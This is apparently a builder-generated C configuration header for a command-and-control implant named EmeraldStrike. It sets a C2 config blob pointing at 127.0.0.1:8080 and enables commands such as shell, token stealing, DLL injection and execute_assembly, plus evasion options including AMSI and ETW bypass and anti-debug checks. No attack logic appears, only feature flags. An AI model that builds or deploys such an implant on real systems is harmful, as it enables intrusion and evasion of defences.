#ifndef EMERALDSTRIKE_CONFIG_H
#define EMERALDSTRIKE_CONFIG_H

// Transport selection - stamped by builder
#define HTTP_TRANSPORT

// Serialized C2 config blob - stamped by builder
static const unsigned char CONFIG_BYTES[] = { 0x32, 0x32, 0x32, 0x32, 0x32, 0x32, 0x32, 0x32, 0x2d, 0x32, 0x32, 0x32, 0x32, 0x2d, 0x32, 0x32, 0x32, 0x32, 0x2d, 0x32, 0x32, 0x32, 0x32, 0x2d, 0x32, 0x32, 0x32, 0x32, 0x32, 0x32, 0x32, 0x32, 0x32, 0x32, 0x32, 0x32, 0x41, 0x42, 0x43, 0x44, 0x45, 0x46, 0x47, 0x48, 0x49, 0x4a, 0x4b, 0x4c, 0x4d, 0x4e, 0x4f, 0x50, 0x51, 0x52, 0x53, 0x54, 0x55, 0x56, 0x57, 0x58, 0x59, 0x5a, 0x61, 0x62, 0x63, 0x64, 0x65, 0x66, 0x00, 0x00, 0x03, 0xe8, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x09, 0x31, 0x32, 0x37, 0x2e, 0x30, 0x2e, 0x30, 0x2e, 0x31, 0x00, 0x00, 0x1f, 0x90, 0x00, 0x00, 0x00, 0x00, 0x0b, 0x4d, 0x6f, 0x7a, 0x69, 0x6c, 0x6c, 0x61, 0x2f, 0x35, 0x2e, 0x30, 0x00, 0x00, 0x00, 0x05, 0x69, 0x6e, 0x64, 0x65, 0x78, 0x00, 0x00, 0x00, 0x04, 0x64, 0x61, 0x74, 0x61, 0x00, 0x00, 0x00, 0x01, 0x71, 0x00 };

// Command selection - stamped by builder
#define INCLUDE_CMD_TOKEN_STORE
// #undef INCLUDE_CMD_SOCKS
#define INCLUDE_CMD_RPORTFWD
#define INCLUDE_CMD_RPORTFWD_LOCAL
#define INCLUDE_CMD_SHELL
// #undef INCLUDE_CMD_LS
// #undef INCLUDE_CMD_CD
// #undef INCLUDE_CMD_PWD
// #undef INCLUDE_CMD_CAT
// #undef INCLUDE_CMD_UPLOAD
// #undef INCLUDE_CMD_DOWNLOAD
// #undef INCLUDE_CMD_EXIT
// #undef INCLUDE_CMD_SLEEP
// #undef INCLUDE_CMD_WHOAMI
#define INCLUDE_CMD_GETUID
#define INCLUDE_CMD_PS
// #undef INCLUDE_CMD_SHINJECT
// #undef INCLUDE_CMD_MIGRATE
// #undef INCLUDE_CMD_LINK
// #undef INCLUDE_CMD_UNLINK
// #undef INCLUDE_CMD_KILL
// #undef INCLUDE_CMD_CP
// #undef INCLUDE_CMD_MV
// #undef INCLUDE_CMD_RM
// #undef INCLUDE_CMD_MKDIR
#define INCLUDE_CMD_INLINE_EXECUTE
// #undef INCLUDE_CMD_EXECUTE_BOFPE
// #undef INCLUDE_CMD_INJECT
#define INCLUDE_CMD_DLLINJECT
#define INCLUDE_CMD_BEACON_GATE
#define INCLUDE_CMD_CHECKIN
#define INCLUDE_CMD_DATA_STORE
// #undef INCLUDE_CMD_CONFIG
// #undef INCLUDE_CMD_SPAWNTO_X64
// #undef INCLUDE_CMD_SPAWNTO_X86
// #undef INCLUDE_CMD_SPAWN
#define INCLUDE_CMD_ARGUE
#define INCLUDE_CMD_EXECUTE_ASSEMBLY
// #undef INCLUDE_CMD_POWERPICK
// #undef INCLUDE_CMD_SCREENSHOT
// #undef INCLUDE_CMD_RUN
// #undef INCLUDE_CMD_EXECUTE
#define INCLUDE_CMD_MAKE_TOKEN
#define INCLUDE_CMD_STEAL_TOKEN
#define INCLUDE_CMD_REV2SELF
#define INCLUDE_CMD_GETPRIVS
// #undef INCLUDE_CMD_PPID
// #undef INCLUDE_CMD_BLOCKDLLS
// #undef INCLUDE_CMD_ENV
// #undef INCLUDE_CMD_DRIVERS
// #undef INCLUDE_CMD_TASKS
// #undef INCLUDE_CMD_SERVICES
// #undef INCLUDE_CMD_SOFTWARE
// #undef INCLUDE_CMD_NETSTAT
// #undef INCLUDE_CMD_ARP
// #undef INCLUDE_CMD_ROUTE
// #undef INCLUDE_CMD_LOCALGROUP
// #undef INCLUDE_CMD_SHARE
// #undef INCLUDE_CMD_DOMAININFO
// #undef INCLUDE_CMD_UAC
// #undef INCLUDE_CMD_DEFENDER
// #undef INCLUDE_CMD_WINDOWLIST
// #undef INCLUDE_CMD_UPTIME
// #undef INCLUDE_CMD_QUSER
// #undef INCLUDE_CMD_FIND
// #undef INCLUDE_CMD_GREP
// #undef INCLUDE_CMD_TREE
// #undef INCLUDE_CMD_STAT
// #undef INCLUDE_CMD_TIMESTOMP
// #undef INCLUDE_CMD_WGET
// #undef INCLUDE_CMD_PSGREP
// #undef INCLUDE_CMD_PROCINFO
// #undef INCLUDE_CMD_CLIPBOARD
// #undef INCLUDE_CMD_PING
// #undef INCLUDE_CMD_DNS
// #undef INCLUDE_CMD_PORTSCAN
// #undef INCLUDE_CMD_CURL
// #undef INCLUDE_CMD_SPOOF_TEST

// Token store (persistent token management)
// #define INCLUDE_CMD_TOKEN_STORE

// SOCKS5 proxy agent-side relay (requires ws2_32.dll at runtime)
// #define INCLUDE_CMD_SOCKS
// Auto-enable SOCKS proxy infrastructure when the socks command is selected
#ifdef INCLUDE_CMD_SOCKS
#ifndef INCLUDE_SOCKS_PROXY
#define INCLUDE_SOCKS_PROXY
#endif
#endif

// Reverse port forwarding (agent-side listener, relay via C2 TLV)
// #define INCLUDE_CMD_RPORTFWD
// Auto-enable rpfwd infrastructure when the rportfwd command is selected
#ifdef INCLUDE_CMD_RPORTFWD
#ifndef INCLUDE_RPFWD
#define INCLUDE_RPFWD
#endif
#endif
// W-D2: rportfwd_local (agent-side onward relay; no C2 data plane)
// #define INCLUDE_CMD_RPORTFWD_LOCAL
#ifdef INCLUDE_CMD_RPORTFWD_LOCAL
#ifndef INCLUDE_RPFWD
#define INCLUDE_RPFWD
#endif
#endif

// Evasion options - stamped by builder
#define SLEEP_MASK_TYPE MASK_DEFAULT
#define INJECTION_TECHNIQUE INJECT_CRT
#define INCLUDE_EVASION_CLEANUP
#define INCLUDE_EVASION_STOMPPE
#define INCLUDE_EVASION_SMARTINJECT
#define INCLUDE_EVASION_AMSI
#define INCLUDE_EVASION_ETW
#define BEACON_GATE_ENABLED 1
#define INCLUDE_EVASION_HELLSHALL
#define HH_HASH_DYNAMIC
#define USE_WININET
#define CALLSTACK_SPOOF_MODE SPOOF_NONE
#define INCLUDE_GUARDRAIL_PRE_SLEEP
#define INCLUDE_GUARDRAIL_ANTI_DEBUG

// Guardrails - stamped by builder (each is an independent pre-flight check)
// #define INCLUDE_GUARDRAIL_PRE_SLEEP
// #define INCLUDE_GUARDRAIL_COMPUTATIONAL_DELAY
// #define INCLUDE_GUARDRAIL_ANTI_DEBUG
// #define INCLUDE_GUARDRAIL_DOMAIN_JOINED
// #define INCLUDE_GUARDRAIL_ANTI_SANDBOX
// #define INCLUDE_GUARDRAIL_ANTI_EMULATION

// Sleepmask COFF data - stamped by builder (UDRL mode only)


// CLR bootstrap PIC shellcode for fork-and-run execute_assembly
// Compiled from src/evasion/clr_bootstrap.cc and stamped by builder


// BOF bootstrap PIC shellcode for fork-and-run inline_execute
// Compiled from src/evasion/bof_bootstrap.cc and stamped by builder


// Sleep mask type constants
#define MASK_NONE    0
#define MASK_DEFAULT 1
#define MASK_EKKO    2
#define MASK_UDRL    3

// Beacon Gate - enable to route Win32 calls through sleepmask (requires MASK_UDRL)
#ifndef BEACON_GATE_ENABLED
#define BEACON_GATE_ENABLED 0
#endif

// Injection technique constants
#define INJECT_CRT     0
#define INJECT_APC     1
#define INJECT_SECTION 2
#define INJECT_CUSTOM  3
#define INJECT_CASCADE 5
#define INJECT_HELLSHALL 4

#ifndef INJECTION_TECHNIQUE
#define INJECTION_TECHNIQUE INJECT_CRT
#endif

// Callstack spoofing mode constants
#define SPOOF_NONE    0
#define SPOOF_WMI     1
#define SPOOF_RPC     2
#define SPOOF_CUSTOM  3

#ifndef CALLSTACK_SPOOF_MODE
#define CALLSTACK_SPOOF_MODE SPOOF_NONE
#endif

// Command macros
// #define INCLUDE_CMD_SHELL
// #define INCLUDE_CMD_LS
// #define INCLUDE_CMD_CD
// #define INCLUDE_CMD_PWD
// #define INCLUDE_CMD_CAT
// #define INCLUDE_CMD_UPLOAD
// #define INCLUDE_CMD_DOWNLOAD
// #define INCLUDE_CMD_EXIT
// #define INCLUDE_CMD_SLEEP
// #define INCLUDE_CMD_WHOAMI
// #define INCLUDE_CMD_GETUID
// #define INCLUDE_CMD_PS
// #define INCLUDE_CMD_SHINJECT
// #define INCLUDE_CMD_MIGRATE
// #define INCLUDE_CMD_LINK
// #define INCLUDE_CMD_UNLINK
// #define INCLUDE_CMD_KILL
// #define INCLUDE_CMD_CP
// #define INCLUDE_CMD_MV
// #define INCLUDE_CMD_RM
// #define INCLUDE_CMD_MKDIR
// #define INCLUDE_CMD_INLINE_EXECUTE
// #define INCLUDE_CMD_EXECUTE_BOFPE
// #define INCLUDE_CMD_INJECT
// #define INCLUDE_CMD_DLLINJECT
// #define INCLUDE_CMD_BEACON_GATE
// #define INCLUDE_CMD_CHECKIN
// #define INCLUDE_CMD_DATA_STORE
// #define INCLUDE_CMD_CONFIG
// #define INCLUDE_CMD_SPAWNTO_X64
// #define INCLUDE_CMD_SPAWNTO_X86
// #define INCLUDE_CMD_SPAWN
// #define INCLUDE_CMD_ARGUE
// #define INCLUDE_CMD_EXECUTE_ASSEMBLY
// #define INCLUDE_CMD_POWERPICK
// #define INCLUDE_CMD_SCREENSHOT
// #define INCLUDE_CMD_RUN
// #define INCLUDE_CMD_EXECUTE
// #define INCLUDE_CMD_MAKE_TOKEN
// #define INCLUDE_CMD_STEAL_TOKEN
// #define INCLUDE_CMD_REV2SELF
// #define INCLUDE_CMD_GETPRIVS
// #define INCLUDE_CMD_PPID
// #define INCLUDE_CMD_BLOCKDLLS


// QoL commands (A+B+C+D batch, 2026-11-08)
// #define INCLUDE_CMD_ENV
// #define INCLUDE_CMD_DRIVERS
// #define INCLUDE_CMD_TASKS
// #define INCLUDE_CMD_SERVICES
// #define INCLUDE_CMD_SOFTWARE
// #define INCLUDE_CMD_NETSTAT
// #define INCLUDE_CMD_ARP
// #define INCLUDE_CMD_ROUTE
// #define INCLUDE_CMD_LOCALGROUP
// #define INCLUDE_CMD_SHARE
// #define INCLUDE_CMD_DOMAININFO
// #define INCLUDE_CMD_UAC
// #define INCLUDE_CMD_DEFENDER
// #define INCLUDE_CMD_WINDOWLIST
// #define INCLUDE_CMD_UPTIME
// #define INCLUDE_CMD_QUSER
// #define INCLUDE_CMD_FIND
// #define INCLUDE_CMD_GREP
// #define INCLUDE_CMD_TREE
// #define INCLUDE_CMD_STAT
// #define INCLUDE_CMD_TIMESTOMP
// #define INCLUDE_CMD_WGET
// #define INCLUDE_CMD_PSGREP
// #define INCLUDE_CMD_PROCINFO
// #define INCLUDE_CMD_CLIPBOARD
// #define INCLUDE_CMD_PING
// #define INCLUDE_CMD_DNS
// #define INCLUDE_CMD_PORTSCAN
// #define INCLUDE_CMD_CURL

// Callstack-spoof verification command: only present when spoofing itself is
// enabled (it is useless otherwise and would be an artifact in default builds)
#if defined(CALLSTACK_SPOOF_MODE) && (CALLSTACK_SPOOF_MODE != SPOOF_NONE)
// #define INCLUDE_CMD_SPOOF_TEST
#endif

#endif // EMERALDSTRIKE_CONFIG_H
